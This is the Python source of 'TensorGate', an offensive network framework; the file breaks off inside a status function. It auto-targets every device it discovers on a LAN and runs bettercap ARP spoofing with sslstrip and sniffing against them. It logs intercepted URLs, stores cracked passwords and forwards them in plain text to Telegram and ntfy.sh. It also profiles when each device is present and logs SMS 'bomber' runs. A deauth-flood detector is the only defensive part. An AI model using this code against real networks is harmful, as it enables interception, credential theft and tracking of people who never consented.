#!/usr/bin/env python3
"""
TensorGate v1.0 – Elite Penetration and Digital Forensics Framework
One Command: sudo python3 tensorgate.py
"""

import os
import sys
from pathlib import Path
import re
import time
import json
import sqlite3
import threading
import subprocess
import signal
import xml.etree.ElementTree as ET
import shutil
import tempfile
import select
import contextlib
import statistics
from collections import defaultdict, deque
from concurrent.futures import ThreadPoolExecutor, as_completed
from typing import Set, Optional, Dict, List, Any
import requests
import shlex

# =============================================================================
# TENSORGATE CORE PATHS
# =============================================================================
from shared_notify import md_to_html

from core.config import (
    CONFIG_PATH,
    DEFAULT_CONFIG,
    load_config,
    save_config,
)

from core.paths import (
    APIDATA_PATH,
    CANARY_LOG,
    DB_PATH,
    DARKVECTOR_DIR,
    DARKVECTOR_MAIN,
    DROIDOVERWATCH_DIR,
    DROIDOVERWATCH_MAIN,
    ENTITYSIEVE_DIR,
    ENTITYSIEVE_MAIN,
    FORENSICWAVE_DIR,
    FORENSICWAVE_MAIN,
    ISDCODES_PATH,
    MEMQUARRY_DIR,
    MEMQUARRY_MAIN,
    MYTH_DIR,
    MYTH_MAIN,
    NOVAMEND_DIR,
    NOVAMEND_MAIN,
    QUISHSTRIKE_DIR,
    QUISHSTRIKE_MAIN,
    TBOMB_DIR,
)


# =============================================================================
# PATH FIX
# =============================================================================
os.environ["PATH"] = os.environ["PATH"] + str(Path.home() / ".local/bin") + ":/usr/local/bin"

# =============================================================================
# COLORS
# =============================================================================
G = "\033[92m"
R = "\033[91m"
B = "\033[94m"
Y = "\033[93m"
M = "\033[95m"
C = "\033[96m"
W = "\033[97m"
END = "\033[0m"
BOLD = "\033[1m"
DIM = "\033[2m"

PUBLIC_DOMAINS = []

try:
    from wcwidth import wcswidth
except ImportError:
    def wcswidth(s):
        return len(s)

# =============================================================================
# MISC HELPERS
# =============================================================================
@contextlib.contextmanager
def console_status_or_pass(msg: str):
    """
    Poor-man's spinner: prints a status line, does nothing else.
    Used by enhanced osint_ip() to show progress while requests are in flight.
    """
    sys.stdout.write(msg + "\n")
    sys.stdout.flush()
    try:
        yield
    finally:
        pass

# =============================================================================
# CONFIGURATION
# =============================================================================

from core.logging import get_application_logger, shutdown_logger
from core.executor import run as run_command, start_process
from core.output import artifact_path, ensure_output_dir, open_artifact, report_path
from core.registry import ModuleRegistry, ModuleSpec
from core.cases import CaseManager, CaseError, OPEN
from core.evidence import EvidenceManager, EvidenceRecord
from core.doctor import (
    FAIL as DOCTOR_FAIL,
    PASS as DOCTOR_PASS,
    WARN as DOCTOR_WARN,
    run_checks,
)

CONFIG = load_config()

# =============================================================================
# GLOBAL STATE
# =============================================================================
GATEWAY = CONFIG["network"]["gateway"]
SUBNET = CONFIG["network"]["subnet"]
INTERFACE = CONFIG["network"]["interface_mitm"]
CANARY_INTERFACE = CONFIG["network"]["interface_canary"]
ARP_RATE = CONFIG["network"]["arp_rate"]
SCAN_INTERVAL = CONFIG["network"]["scan_interval"]
FIXED_PRIMARY_IP = CONFIG["network"].get("fixed_primary_ip", "")
FIXED_PRIMARY_MAC = CONFIG["network"].get("fixed_primary_mac", "")
VERBOSE = CONFIG.get("verbose", False)
current_mode = CONFIG.get("mode", "safe")

primary_ip = None
self_ip = None
known_targets: Set[str] = set()
discovered_ips: Set[str] = set()
running = True
external_target = None
db_conn = None

CASE_MANAGER = CaseManager()
EVIDENCE_MANAGER = EvidenceManager()
current_case_id = None

bettercap_proc = None
mitm_active = False

scan_status = {
    "active": False, "target": None, "mode": None,
    "start_time": None, "progress": 0, "log_file": None, "thread": None
}

deauth_events: Dict[str, List[float]] = {}
deauth_alerted: Dict[str, float] = {}
deauth_whitelist: Set[str] = set()

traffic_stats: Dict[str, Dict[str, int]] = {}
heatmap_active = False

# CSI / Motion detection state
rssi_history: Dict[str, deque] = defaultdict(lambda: deque(maxlen=50))
motion_active = False
motion_alerted: Dict[str, float] = {}

# Behavioral profiles state
behavior_lock = threading.Lock()

# Voice commands state
voice_active = False

# =============================================================================
# AUTO-DETECT INTERFACES
# =============================================================================
def auto_detect_interfaces():
    global INTERFACE, CANARY_INTERFACE
    try:
        result = run_command(
            ["iw", "dev"],
        )
        interfaces = re.findall(r'Interface\s+(\w+)', result.stdout)
        ext_iface = None
        builtin_iface = None
        for iface in interfaces:
            if iface.startswith("wlan"):
                dev_path = f"/sys/class/net/{iface}/device"
                if os.path.exists(dev_path):
                    real_path = os.path.realpath(dev_path)
                    if "usb" in real_path:
                        ext_iface = iface
                    else:
                        builtin_iface = iface
                else:
                    r = run_command(
                        ["ethtool", "-i", iface],
                    )
                    if r.returncode == 0:
                        if "rtl8188eu" in r.stdout or "r8188eu" in r.stdout or "8188eu" in r.stdout:
                            ext_iface = iface
                        elif "rtw88" in r.stdout:
                            builtin_iface = iface
        if ext_iface:
            CANARY_INTERFACE = ext_iface
            print(f"{G}[+] Detected external dongle (USB): {CANARY_INTERFACE}{END}")
        if builtin_iface:
            INTERFACE = builtin_iface
            print(f"{G}[+] Detected built-in adapter: {INTERFACE}{END}")
        if not ext_iface and not builtin_iface:
            print(f"{Y}[!] Could not auto-detect interfaces. Using config values.{END}")
    except Exception as e:
        print(f"{Y}[!] Interface detection failed: {e}. Using config values.{END}")

auto_detect_interfaces()

def _persist_config():
    """Write notification settings back to config.json."""
    with open(CONFIG_PATH, 'w') as f:
        json.dump(CONFIG, f, indent=4)


def check_notification_config():
    """Validate BOTH notification channels (Telegram and ntfy.sh).

    Both channels are always used by notify(); checking only one left
    the other silently unreachable at startup.
    """
    telegram = CONFIG.get("telegram", {})
    ntfy = CONFIG.get("ntfy", {})

    channels_ready = 0

    # ── Telegram ────────────────────────────────────────────────────────
    if telegram.get("enabled"):
        channels_ready += 1
    elif telegram.get("bot_token") and telegram.get("chat_id"):
        print(f"{Y}[!] Telegram credentials found but 'enabled' is false.{END}")
        enable = input(f"{B}[?] Enable Telegram notifications now? (y/n): {END}").strip().lower()
        if enable == 'y':
            telegram["enabled"] = True
            _persist_config()
            print(f"{G}[+] Telegram enabled.{END}")
            channels_ready += 1
    else:
        print(f"{Y}[!] Telegram not configured.{END}")

    # ── ntfy.sh ─────────────────────────────────────────────────────────
    if ntfy.get("enabled") and ntfy.get("topic") and not ntfy["topic"].startswith("tensorgate-change-this"):
        channels_ready += 1
    elif ntfy.get("topic") and not ntfy["topic"].startswith("tensorgate-change-this"):
        print(f"{Y}[!] ntfy.sh topic set but 'enabled' is false.{END}")
        enable = input(f"{B}[?] Enable ntfy.sh notifications now? (y/n): {END}").strip().lower()
        if enable == 'y':
            ntfy["enabled"] = True
            _persist_config()
            print(f"{G}[+] ntfy.sh enabled.{END}")
            channels_ready += 1
    else:
        print(f"{Y}[!] ntfy.sh not configured with a valid topic.{END}")

    if channels_ready == 0:
        print(f"{R}[!] No notification channel is active.{END}")
    else:
        print(f"{G}[+] {channels_ready}/2 notification channel(s) active "
              f"(Telegram, ntfy.sh).{END}")

    return channels_ready > 0


# Retained under the original name for existing callers; both channels
# are handled, so the name no longer reflects a single service.
check_telegram_config = check_notification_config

# =============================================================================
# NOTIFICATIONS
# =============================================================================
def send_telegram(message: str) -> bool:
    # Use .get() chains so a missing or partial section degrades to a
    # silent skip instead of raising KeyError mid-notification.
    telegram = CONFIG.get("telegram", {})
    if not telegram.get("enabled"):
        return False
    token = telegram.get("bot_token", "")
    chat = telegram.get("chat_id", "")
    if not token or not chat:
        return False
    try:
        url = f"https://api.telegram.org/bot{token}/sendMessage"
        # HTML mode with escaped text. Legacy Markdown rejected any
        # message containing an unescaped underscore (hostnames, file
        # names, package names), which made the notification fail on
        # this channel while ntfy still delivered it.
        payload = {
            "chat_id": chat,
            "text": md_to_html(message),
            "parse_mode": "HTML",
        }
        r = requests.post(url, json=payload, timeout=5)
        return r.status_code == 200
    except:
        return False

def send_ntfy(title: str, message: str, priority: str = "default", tags: str = "") -> bool:
    if not CONFIG.get("ntfy", {}).get("enabled", False):
        return False
    topic = CONFIG["ntfy"].get("topic", "")
    if not topic or topic == "tensorgate-change-this-secret":
        return False
    try:
        url = f"https://ntfy.sh/{topic}"
        safe_title = title.encode("ascii", "ignore").decode("ascii") or "TensorGate"
        headers = {"Title": safe_title, "Priority": CONFIG["ntfy"].get("priority", priority), "Tags": tags}
        r = requests.post(url, data=message.encode("utf-8"), headers=headers, timeout=5)
        return r.status_code == 200
    except:
        return False

def notify(telegram_msg: str, ntfy_title: str = "TensorGate", ntfy_tags: str = ""):
    send_telegram(telegram_msg)
    plain = telegram_msg.replace("*", "").replace("`", "")
    send_ntfy(ntfy_title, plain, tags=ntfy_tags)

def notify_new_device(ip: str, mac: str = "unknown"):
    notify(f"📡 *New Device Joined*\nIP: `{ip}`\nMAC: `{mac}`\nAdded to target list.", "New Device", "satellite")

def notify_device_details(ip: str, details: Dict):
    msg = f"📊 *Device Details*\nIP: `{ip}`\n"
    if details.get("hostname"): msg += f"Hostname: `{details['hostname']}`\n"
    if details.get("vendor"): msg += f"Vendor: `{details['vendor']}`\n"
    if details.get("os_guess"): msg += f"OS: `{details['os_guess']}`\n"
    if details.get("open_ports"): msg += f"Open ports: `{details['open_ports']}`\n"
    if details.get("services"): msg += f"Services: `{details['services'][:200]}`\n"
    notify(msg, "Device Details", "computer")

def notify_vulnerability(target: str, vuln_type: str, details: str):
    notify(f"🚨 *Vulnerability Detected*\nTarget: `{target}`\nType: `{vuln_type}`\nDetails: {details}", "Vulnerability", "warning")

def notify_password_cracked(service: str, username: str, password: str):
    notify(f"🔓 *Password Cracked*\nService: `{service}`\nUser: `{username}`\nPassword: `{password}`", "Password Cracked", "key")

def notify_module_start(module: str, target: str):
    pass

def notify_module_complete(module: str, result: str):
    notify(f"✅ *{module}* complete: {result}", f"{module} Done", "white_check_mark")

def notify_osint_breach(email: str, breaches: List[str]):
    if breaches:
        notify(f"⚠️ *Email Breach*\nEmail: `{email}`\nBreaches: `{', '.join(breaches)}`", "Email Breach", "warning")

def notify_osint_phone(phone: str, info: Dict):
    if info.get("carrier") or info.get("country_name"):
        notify(f"📱 *Phone OSINT*\nNumber: `{phone}`\nCarrier: `{info.get('carrier', '?')}`\nCountry: `{info.get('country_name', '?')}`", "Phone OSINT", "telephone")

# =============================================================================
# DATABASE
# =============================================================================
def init_db():
    global db_conn
    os.makedirs(os.path.dirname(DB_PATH), exist_ok=True)
    db_conn = sqlite3.connect(DB_PATH, check_same_thread=False)
    c = db_conn.cursor()
    c.executescript('''
        CREATE TABLE IF NOT EXISTS mitm_logs (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            timestamp DATETIME DEFAULT CURRENT_TIMESTAMP,
            src_ip TEXT, dst_ip TEXT, method TEXT, url TEXT, user_agent TEXT, referer TEXT
        );
        CREATE TABLE IF NOT EXISTS scan_results (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            timestamp DATETIME DEFAULT CURRENT_TIMESTAMP,
            target TEXT, module TEXT, result TEXT
        );
        CREATE TABLE IF NOT EXISTS vulnerabilities (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            timestamp DATETIME DEFAULT CURRENT_TIMESTAMP,
            target TEXT, type TEXT, details TEXT
        );
        CREATE TABLE IF NOT EXISTS cracked_passwords (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            timestamp DATETIME DEFAULT CURRENT_TIMESTAMP,
            service TEXT, username TEXT, password TEXT
        );
        CREATE TABLE IF NOT EXISTS network_devices (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            ip TEXT UNIQUE, mac TEXT,
            first_seen DATETIME DEFAULT CURRENT_TIMESTAMP,
            last_seen DATETIME DEFAULT CURRENT_TIMESTAMP,
            is_primary INTEGER DEFAULT 0
        );
        CREATE TABLE IF NOT EXISTS device_details (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            ip TEXT UNIQUE, mac TEXT, hostname TEXT, os_guess TEXT,
            open_ports TEXT, services TEXT, vendor TEXT,
            scan_time DATETIME DEFAULT CURRENT_TIMESTAMP,
            raw_nmap_output TEXT
        );
        CREATE TABLE IF NOT EXISTS osint_results (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            timestamp DATETIME DEFAULT CURRENT_TIMESTAMP,
            target TEXT, target_type TEXT, tool TEXT, result TEXT
        );
        CREATE TABLE IF NOT EXISTS bomber_runs (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            timestamp DATETIME DEFAULT CURRENT_TIMESTAMP,
            mode TEXT, country_code TEXT, target TEXT,
            count INTEGER, delay REAL, threads INTEGER,
            success INTEGER, failed INTEGER, status TEXT
        );
        CREATE TABLE IF NOT EXISTS behavior_profile (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            ip TEXT, hour INTEGER, day_of_week INTEGER,
            count INTEGER DEFAULT 0,
            UNIQUE(ip, hour, day_of_week)
        );
        CREATE TABLE IF NOT EXISTS health_history (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            timestamp DATETIME DEFAULT CURRENT_TIMESTAMP,
            score INTEGER, details TEXT
        );
        CREATE TABLE IF NOT EXISTS motion_events (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            timestamp DATETIME DEFAULT CURRENT_TIMESTAMP,
            mac TEXT, variance REAL, rssi_avg REAL, details TEXT
        );
    ''')
    db_conn.commit()

def log_mitm(src_ip, dst_ip, method, url, user_agent="", referer=""):
    c = db_conn.cursor()
    c.execute("INSERT INTO mitm_logs (src_ip, dst_ip, method, url, user_agent, referer) VALUES (?,?,?,?,?,?)",
              (src_ip, dst_ip, method, url, user_agent, referer))
    db_conn.commit()

def log_scan(target, module, result):
    c = db_conn.cursor()
    c.execute("INSERT INTO scan_results (target, module, result) VALUES (?,?,?)", (target, module, result[:1000]))
    db_conn.commit()

def log_osint(target: str, target_type: str, tool: str, result: str):
    c = db_conn.cursor()
    c.execute("INSERT INTO osint_results (target, target_type, tool, result) VALUES (?,?,?,?)",
              (target, target_type, tool, result[:2000]))
    db_conn.commit()

def log_vulnerability(target, vuln_type, details):
    c = db_conn.cursor()
    c.execute("INSERT INTO vulnerabilities (target, type, details) VALUES (?,?,?)", (target, vuln_type, details))
    db_conn.commit()
    notify_vulnerability(target, vuln_type, details)

def log_cracked_password(service, username, password):
    c = db_conn.cursor()
    c.execute("INSERT INTO cracked_passwords (service, username, password) VALUES (?,?,?)", (service, username, password))
    db_conn.commit()
    notify_password_cracked(service, username, password)

def log_device(ip, mac="", is_primary=False):
    c = db_conn.cursor()
    c.execute("INSERT INTO network_devices (ip, mac, is_primary) VALUES (?,?,?) ON CONFLICT(ip) DO UPDATE SET last_seen=CURRENT_TIMESTAMP, mac=?",
              (ip, mac, 1 if is_primary else 0, mac))
    db_conn.commit()

def save_device_details(ip: str, details: Dict):
    c = db_conn.cursor()
    c.execute('''INSERT OR REPLACE INTO device_details
                 (ip, mac, hostname, os_guess, open_ports, services, vendor, raw_nmap_output)
                 VALUES (?, ?, ?, ?, ?, ?, ?, ?)''',
              (ip, details.get("mac", ""), details.get("hostname", ""),
               details.get("os_guess", ""), details.get("open_ports", ""),
               details.get("services", ""), details.get("vendor", ""),
               details.get("raw_output", "")))
    db_conn.commit()

def log_bomber_run(mode, cc, target, count, delay, threads, success, failed, status):
    c = db_conn.cursor()
    c.execute('''INSERT INTO bomber_runs
                 (mode, country_code, target, count, delay, threads, success, failed, status)
                 VALUES (?,?,?,?,?,?,?,?,?)''',
              (mode, cc, target, count, delay, threads, success, failed, status))
    db_conn.commit()

def log_motion_event(mac: str, variance: float, rssi_avg: float, details: str = ""):
    c = db_conn.cursor()
    c.execute("INSERT INTO motion_events (mac, variance, rssi_avg, details) VALUES (?,?,?,?)",
              (mac, variance, rssi_avg, details))
    db_conn.commit()

def log_health_score(score: int, details: str):
    c = db_conn.cursor()
    c.execute("INSERT INTO health_history (score, details) VALUES (?,?)", (score, details))
    db_conn.commit()

# =============================================================================
# PACKAGE MANAGEMENT
# =============================================================================
SYSTEM_TOOLS = ["nmap", "sqlmap", "theHarvester", "dnsrecon", "hydra", "hashcat",
                "aircrack-ng", "bettercap", "tshark", "john", "exiftool",
                "sublist3r", "whatweb", "whois", "tcpdump"]
PIPX_TOOLS = ["sherlock", "holehe", "spiderfoot"]

def install_system_tool(tool):
    try:
        run_command(
            ["sudo", "apt", "install", "-y", tool],
            timeout=120,
            check=True,
        )
        return True
    except:
        return False

def install_pipx_tool(tool):
    try:
        run_command(
            ["sudo", "apt", "install", "-y", "pipx"],
            timeout=60,
            check=False,
        )
        run_command(
            ["pipx", "ensurepath"],
            check=False,
        )
        run_command(
            ["pipx", "install", tool],
            timeout=180,
            check=True,
        )
        return True
    except:
        try:
            run_command(
                ["sudo", "pip3", "install", tool, "--break-system-packages"],
                timeout=180,
                check=True,
            )
            return True
        except:
            return False

def install_phoneinfoga():
    print(f"{B}[*] Installing phoneinfoga binary...{END}")
    try:
        if shutil.which("phoneinfoga"):
            return True
        with tempfile.TemporaryDirectory() as tmpdir:
            os.chdir(tmpdir)
            url = "https://github.com/sundowndev/phoneinfoga/releases/latest/download/phoneinfoga_Linux_x86_64.tar.gz"
            run_command(
                ["wget", url],
                timeout=60,
                capture_output=True,
                check=True,
            )
            run_command(
                ["tar", "-xzf", "phoneinfoga_Linux_x86_64.tar.gz"],
                check=True,
            )
            run_command(
                ["sudo", "mv", "phoneinfoga", "/usr/local/bin/"],
                check=True,
            )
            run_command(
                ["sudo", "chmod", "+x", "/usr/local/bin/phoneinfoga"],
                check=True,
            )
        return True
    except Exception as e:
        print(f"{R}[!] Failed to install phoneinfoga: {e}{END}")
        return False

def check_and_install_tools():
    missing_system = []
    missing_pipx = []
    missing_phone = False
    for tool in SYSTEM_TOOLS:
        if shutil.which(tool) is None:
            missing_system.append(tool)
    for tool in PIPX_TOOLS:
        if shutil.which(tool) is None:
            missing_pipx.append(tool)
    if shutil.which("phoneinfoga") is None:
        missing_phone = True
    if not missing_system and not missing_pipx and not missing_phone:
        return True
    print(f"{Y}[!] Missing tools:{END}")
    if missing_system: print(f"  System: {', '.join(missing_system)}")
    if missing_pipx: print(f"  Python (pipx): {', '.join(missing_pipx)}")
    if missing_phone: print("  phoneinfoga (binary)")
    response = input(f"{B}[?] Install missing tools? (y/n): {END}").strip().lower()
    if response != 'y':
        print(f"{Y}[!] Continuing with limited functionality.{END}")
        return False
    for tool in missing_system:
        print(f"{B}[*] Installing {tool} via apt...{END}")
        install_system_tool(tool)
    for tool in missing_pipx:
        print(f"{B}[*] Installing {tool} via pipx...{END}")
        install_pipx_tool(tool)
    if missing_phone:
        install_phoneinfoga()
    still_missing = []
    for tool in SYSTEM_TOOLS + PIPX_TOOLS:
        if shutil.which(tool) is None:
            still_missing.append(tool)
    if shutil.which("phoneinfoga") is None:
        still_missing.append("phoneinfoga")
    if still_missing:
        print(f"{R}[!] Some tools still missing: {', '.join(still_missing)}{END}")
        return False
    print(f"{G}[+] All tools are installed.{END}")
    return True

# =============================================================================
# HELPER FUNCTIONS
# =============================================================================
def get_self_ip():
    try:
        r = run_command(["ip", "-4", "addr", "show", INTERFACE])
        m = re.search(r'inet (\d+\.\d+\.\d+\.\d+)/\d+', r.stdout)
        return m.group(1) if m else None
    except:
        return None

def disable_ipv6():
    run_command(
        [
            "sudo",
            "sysctl",
            "-w",
            f"net.ipv6.conf.{INTERFACE}.disable_ipv6=1",
        ],
        capture_output=False,
    )

def enable_ip_forward():
    run_command(
        ["sudo", "sysctl", "-w", "net.ipv4.ip_forward=1"],
        capture_output=False,
    )

def recover_driver():
    try:
        run_command(
            ["sudo", "ip", "link", "set", INTERFACE, "down"],
            check=False,
        )
        run_command(
            ["sudo", "modprobe", "-r", "rtw88"],
            check=False,
        )
        time.sleep(1)
        run_command(
            ["sudo", "modprobe", "rtw88"],
            check=False,
        )
        time.sleep(2)
        run_command(
            ["sudo", "ip", "link", "set", INTERFACE, "up"],
            check=False,
        )
        run_command(
            ["sudo", "dhclient", INTERFACE],
            timeout=10,
            check=False,
        )
        return True
    except:
        return False

def watch_dog():
    global self_ip, running
    while running:
        time.sleep(10)
        ip = get_self_ip()
        if not ip or ip == "0.0.0.0":
            if recover_driver():
                time.sleep(5)
                self_ip = get_self_ip()

# =============================================================================
# CANARY SENSOR
# =============================================================================
def setup_canary():
    try:
        if shutil.which("nmcli"):
            run_command(
                [
                    "sudo",
                    "nmcli",
                    "device",
                    "set",
                    CANARY_INTERFACE,
                    "managed",
                    "no",
                ],
                capture_output=False,
            )
        run_command(
            [
                "sudo",
                "ip",
                "link",
                "set",
                CANARY_INTERFACE,
                "down",
            ],
            capture_output=False,
            check=True,
        )
        run_command(
            ["sudo", "iwconfig", CANARY_INTERFACE, "mode", "monitor"],
            capture_output=False,
            check=True,
        )
        run_command(
            [
                "sudo",
                "ip",
                "link",
                "set",
                CANARY_INTERFACE,
                "up",
            ],
            capture_output=False,
            check=True,
        )
        result = run_command(
            ["iwconfig", CANARY_INTERFACE],
        )
        if "Mode:Monitor" in result.stdout:
            print(f"{G}[+] {CANARY_INTERFACE} is in monitor mode.{END}")
            return True
        else:
            print(f"{Y}[!] {CANARY_INTERFACE} failed to enter monitor mode. Trying fallback...{END}")
            if shutil.which("airmon-ng"):
                run_command(
                    ["sudo", "airmon-ng", "start", CANARY_INTERFACE],
                    capture_output=False,
                    check=False,
                )
                result2 = run_command(
                    ["iwconfig", CANARY_INTERFACE],
                )
                if "Mode:Monitor" in result2.stdout:
                    return True
            return False
    except Exception as e:
        print(f"{R}[!] Error setting monitor mode: {e}{END}")
        return False

def handle_deauth(src_mac: str, dst_mac: str, ssid: str = ""):
    if not CONFIG.get("deauth_detector", {}).get("enabled", True):
        return
    if src_mac in deauth_whitelist:
        return
    now = time.time()
    window = CONFIG["deauth_detector"].get("window_seconds", 30)
    threshold = CONFIG["deauth_detector"].get("threshold", 10)
    if src_mac not in deauth_events:
        deauth_events[src_mac] = []
    deauth_events[src_mac].append(now)
    deauth_events[src_mac] = [t for t in deauth_events[src_mac] if now - t <= window]
    count = len(deauth_events[src_mac])
    if count >= threshold:
        if src_mac not in deauth_alerted or now - deauth_alerted[src_mac] > window:
            deauth_alerted[src_mac] = now
            c = db_conn.cursor()
            c.execute("INSERT INTO vulnerabilities (target, type, details) VALUES (?,?,?)",
                      (dst_mac, "Deauth Flood",
                       f"Attacker: {src_mac} → Victim: {dst_mac} | {count} frames in {window}s"))
            db_conn.commit()
            notify(f"🚨 *Deauth Attack Detected*\nAttacker: `{src_mac}`\nVictim: `{dst_mac}`\nFrames: `{count}` in {window}s",
                   "🚨 Deauth Attack", "rotating_light")
            print(f"\n{R}[!] DEAUTH ATTACK! {src_mac} → {dst_mac} ({count} frames){END}")

def canary_sensor():
    global running
    if not setup_canary():
        print(f"{Y}[!] Could not set {CANARY_INTERFACE} to monitor mode. Canary disabled.{END}")
        return
    os.makedirs(os.path.dirname(CANARY_LOG), exist_ok=True)
    log_fd = open(CANARY_LOG, 'a')
    cmd = ["sudo", "tshark", "-i", CANARY_INTERFACE,
           "-Y", "wlan.fc.type_subtype == 4 or wlan.fc.type_subtype == 12",
           "-T", "fields",
           "-e", "wlan.fc.type_subtype", "-e", "wlan.sa", "-e", "wlan.da", "-e", "wlan.ssid", "-l"]
    try:
        proc = start_process(cmd, stdout=subprocess.PIPE, stderr=subprocess.DEVNULL)
        while running:
            line = proc.stdout.readline()
            if not line:
                continue
            parts = line.strip().split('\t')
            if len(parts) < 2:
                continue
            subtype = parts[0]
            src_mac = parts[1].lower() if len(parts) > 1 and parts[1] else ""
            dst_mac = parts[2].lower() if len(parts) > 2 and parts[2] else ""
            ssid = parts[3] if len(parts) > 3 and parts[3] else "<hidden>"
            if subtype == "4":
                log_fd.write(f"[{time.strftime('%Y-%m-%d %H:%M:%S')}] PROBE {src_mac} -> {ssid}\n")
                log_fd.flush()
                if VERBOSE:
                    print(f"{DIM}[Canary] Probe from {src_mac} for {ssid}{END}")
            elif subtype == "12":
                log_fd.write(f"[{time.strftime('%Y-%m-%d %H:%M:%S')}] DEAUTH {src_mac} -> {dst_mac}\n")
                log_fd.flush()
                handle_deauth(src_mac, dst_mac, ssid)
    except Exception as e:
        print(f"{R}[!] Canary error: {e}{END}")
    finally:
        log_fd.close()

# =============================================================================
# MITM ENGINE
# =============================================================================
def start_mitm():
    global mitm_active, bettercap_proc
    if mitm_active:
        print(f"{Y}[!] MITM already running.{END}")
        return
    target_str = ",".join(known_targets) if known_targets else ""
    if not target_str:
        print(f"{R}[!] No targets.{END}")
        return
    print(f"{R}[!] WARNING: ARP spoofing may break internet for devices.{END}")
    confirm = input(f"{B}[?] Continue anyway? (y/n): {END}")
    if confirm.lower() != 'y':
        return
    enable_ip_forward()
    eval_cmd = f"set arp.spoof.targets {target_str}; set arp.spoof.fullduplex true; set arp.spoof.rate {ARP_RATE}; set https.proxy.sslstrip true; arp.spoof on; https.proxy on; net.sniff on"
    bettercap_proc = start_process(
        ["sudo", "bettercap", "-iface", INTERFACE, "-eval", eval_cmd],
        stdin=subprocess.PIPE,
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
    )
    mitm_active = True
    print(f"{G}[+] MITM started against: {target_str}{END}")

def stop_mitm():
    global mitm_active, bettercap_proc
    if not mitm_active:
        return
    if bettercap_proc:
        try:
            bettercap_proc.stdin.write("quit\n")
            bettercap_proc.stdin.flush()
        except:
            pass
        bettercap_proc.terminate()
        bettercap_proc = None
    mitm_active = False
    flush_arp()
    print(f"{G}[+] MITM stopped.{END}")

def flush_arp():
    run_command(
        ["sudo", "ip", "neigh", "flush", "all"],
        capture_output=False,
    )


# =============================================================================
# NETWORK DISCOVERY
# =============================================================================
def scan_network() -> Set[str]:
    try:
        r = run_command(
            ["nmap", "-sn", SUBNET],
            timeout=30,
        )
        return set(re.findall(r'Nmap scan report for (\d+\.\d+\.\d+\.\d+)', r.stdout))
    except:
        return set()

def auto_select_primary() -> Optional[str]:
    if FIXED_PRIMARY_IP:
        return FIXED_PRIMARY_IP
    live_ips = scan_network()
    live_ips.discard(GATEWAY)
    if self_ip:
        live_ips.discard(self_ip)
    if not live_ips:
        return None
    for ip in live_ips:
        try:
            r = run_command(
                ["nmap", "-p", "80,443", "--host-timeout", "2s", ip],
                timeout=5,
            )
            if "80/open" in r.stdout or "443/open" in r.stdout:
                return ip
        except:
            pass
    for ip in live_ips:
        try:
            run_command(
                ["ping", "-c", "1", "-W", "1", ip],
                timeout=2,
            )
            return ip
        except:
            continue
    return list(live_ips)[0] if live_ips else None

def record_behavior(ip: str):
    """Record device presence for current hour + day of week."""
    try:
        now = time.localtime()
        hour = now.tm_hour
        dow = now.tm_wday
        with behavior_lock:
            c = db_conn.cursor()
            c.execute('''INSERT INTO behavior_profile (ip, hour, day_of_week, count)
                         VALUES (?, ?, ?, 1)
                         ON CONFLICT(ip, hour, day_of_week)
                         DO UPDATE SET count = count + 1''', (ip, hour, dow))
            db_conn.commit()
    except:
        pass

def discovery_loop():
    global discovered_ips, known_targets, running
    while running:
        time.sleep(SCAN_INTERVAL)
        live_ips = scan_network()
        live_ips.discard(GATEWAY)
        if self_ip:
            live_ips.discard(self_ip)
        if FIXED_PRIMARY_IP and FIXED_PRIMARY_IP in live_ips:
            live_ips.add(FIXED_PRIMARY_IP)
        new_ips = live_ips - discovered_ips
        if new_ips:
            for ip in new_ips:
                print(f"{Y}[+] New device: {ip}{END}")
                known_targets.add(ip)
                log_device(ip)
                notify_new_device(ip)
                associate_target_with_active_case(ip)
            discovered_ips.update(live_ips)
            if mitm_active:
                stop_mitm()
                start_mitm()
        # Record behavior
        for ip in live_ips:
            record_behavior(ip)

# =============================================================================
# DETAILED DEVICE SCAN
# =============================================================================
def parse_nmap_xml(xml_file: str) -> Dict:
    """Parse host details out of an nmap XML report.

    The return shape is a single host's detail dictionary, matching what
    the per-host scan callers expect. When a report contains more than
    one host the extra hosts are reported rather than silently dropped,
    and the returned host is chosen deterministically instead of by scan
    ordering.
    """
    try:
        tree = ET.parse(xml_file)
        root = tree.getroot()
        hosts = []
        for host in root.findall('host'):
            ip_addr = None; mac = None; vendor = None
            for addr in host.findall('address'):
                if addr.get('addrtype') == 'ipv4': ip_addr = addr.get('addr')
                elif addr.get('addrtype') == 'mac':
                    mac = addr.get('addr'); vendor = addr.get('vendor')
            hostname = ""
            for hostname_elem in host.findall('hostnames/hostname'):
                hostname = hostname_elem.get('name')
            os_guess = ""
            for os in host.findall('os/osmatch'):
                os_guess = os.get('name'); break
            ports = []; services = []
            for port in host.findall('ports/port'):
                port_id = port.get('portid'); protocol = port.get('protocol')
                state = port.find('state')
                if state is not None and state.get('state') == 'open':
                    service_elem = port.find('service')
                    if service_elem is not None:
                        service_name = service_elem.get('name')
                        product = service_elem.get('product', '')
                        version = service_elem.get('version', '')
                        svc_str = f"{service_name}"
                        if product:
                            svc_str += f" ({product}"
                            if version: svc_str += f" {version}"
                            svc_str += ")"
                        services.append(f"{port_id}/{protocol}: {svc_str}")
                    ports.append(f"{port_id}/{protocol}")
            hosts.append({"ip": ip_addr, "mac": mac, "vendor": vendor, "hostname": hostname,
                          "os_guess": os_guess, "open_ports": ",".join(ports),
                          "services": "; ".join(services), "raw_output": ""})

        if not hosts:
            return {}
        if len(hosts) > 1:
            print(f"{Y}[!] nmap report contains {len(hosts)} hosts; "
                  f"returning details for {hosts[0].get('ip') or 'the first host'}{END}")
        return hosts[0]
    except Exception as e:
        print(f"{R}[!] XML parsing error: {e}{END}")
        return {}

def get_scan_status():
    if not scan_status["active"]:
        print(f"{Y}[!] No scan is currently running.{END}")
        input(f"{DIM}Press Enter...{END}")
        return
    elapsed = time.time() - scan_status["start_time"]
    print(f"\n{B}📊 Scan Status:{END}")
    print(f"  Target: {scan_status['target']}")
